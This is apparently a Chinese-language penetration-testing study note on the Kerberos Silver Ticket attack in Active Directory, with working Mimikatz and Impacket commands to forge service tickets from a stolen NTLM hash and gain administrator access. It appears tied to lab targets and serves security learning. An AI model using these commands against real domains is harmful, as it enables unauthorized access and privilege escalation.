# 💥 Kerberos 白銀票據攻擊 (silver-ticket)

本文件說明 Active Directory 環境中，當攻擊者取得特定服務帳戶的 NTLM Hash 後，偽造 Service Ticket (TGS) 發起「白銀票據 (Silver Ticket)」攻擊的原理、生成條件與實作技巧。

---

## 🔍 漏洞成因與原理

在 Kerberos 身份驗證流程中：
1. 客戶端憑 TGT 向 KDC (網域控制器) 申請針對特定服務的 TGS 票據。
2. KDC 使用該「目標服務帳號自身密碼的 NTLM Hash (或 AES 金鑰)」對 TGS 進行加密簽發。
3. 客戶端將 TGS 呈交給應用伺服器（例如 IIS Web、MSSQL、CIFS 檔案共享）。
4. **應用伺服器自行使用其本地密碼 Hash 解密並驗證 TGS，完全不會向網域控制器 (DC) 進行二次驗證或確認**。

### 白銀票據特性
如果攻擊者透過 Kerberoasting 破解、DCSync 或記憶體提取（Mimikatz / secretsdump）取得了該**服務帳戶的 NTLM Hash**，攻擊者即可自行在本地鍛造合法的 TGS（即 Silver Ticket）：
- **無須經過 DC**：所有通訊僅發生在攻擊者與目標服務主機之間，完全不驚動 KDC。
- **權限提升**：即使該服務帳戶在網域中只是普通使用者，攻擊者在偽造票據時可以將 PAC (Privilege Attribute Certificate) 中的使用者群組填入 `Domain Admins` (SID -512)，使得目標服務視其為全權管理員。
- **作用範圍**：僅限於該服務本身（例如 HTTP、CIFS、HOST、MSSQL），無法用來存取其他未授權之網域服務。

---

## 🛠️ 常見利用與繞過技巧

### 1. 鍛造白銀票據的必要條件
1. **Domain Name**（例如 `corp.com`）
2. **Domain SID**（例如 `S-1-5-21-1987370270-658905905-1781884369`）
3. **目標 SPN 與主機名**（例如 `HTTP/web04.corp.com`）
4. **服務帳戶名稱與 NTLM Hash**（例如 `iis_service` 的 Hash `a11e808659d5ec5b6c4f43c1e5a0972d`）
5. **欲偽造的使用者名稱**（通常為 `Administrator`）

### 2. 使用 Mimikatz 偽造並注入票據 (Pass-the-Ticket)
在取得必要資訊後，於 Windows 目標終端開啟 Mimikatz 執行：
```powershell
# 偽造針對 HTTP 服務的白銀票據，並直接寫入當前記憶體工作階段 (/ptt)
kerberos::golden /domain:corp.com /sid:S-1-5-21-1987370270-658905905-1781884369 /rc4:a11e808659d5ec5b6c4f43c1e5a0972d /user:Administrator /service:http /target:web04.corp.com /ptt
```

### 3. 驗證票據存取
注入完成後，檢查記憶體中的 Kerberos 票據並發起請求：
```powershell
# 查詢記憶體快取票據
klist

# 存取先前回報 401 Unauthorized 的目標服務
iwr -UseDefaultCredentials http://web04.corp.com
```

### 4. 使用 Impacket ticketer 遠端鍛造 (Kali 攻擊機)
```bash
# 產出 ccache 格式票據
ticketer.py -nthash <SERVICE_NTLM_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN> -spn cifs/<TARGET_FQDN> Administrator

# 匯入環境變數並利用
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass <TARGET_FQDN>
```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[Windows Active Directory 驗證]]（取得服務帳戶 `iis_service` 的 NTLM Hash 後，利用其網域 SID 與 HTTP SPN，使用 Mimikatz 生成偽造的 Silver Ticket 並注入記憶體，成功繞過 IIS 401 驗證取得網站後台機敏權限）。
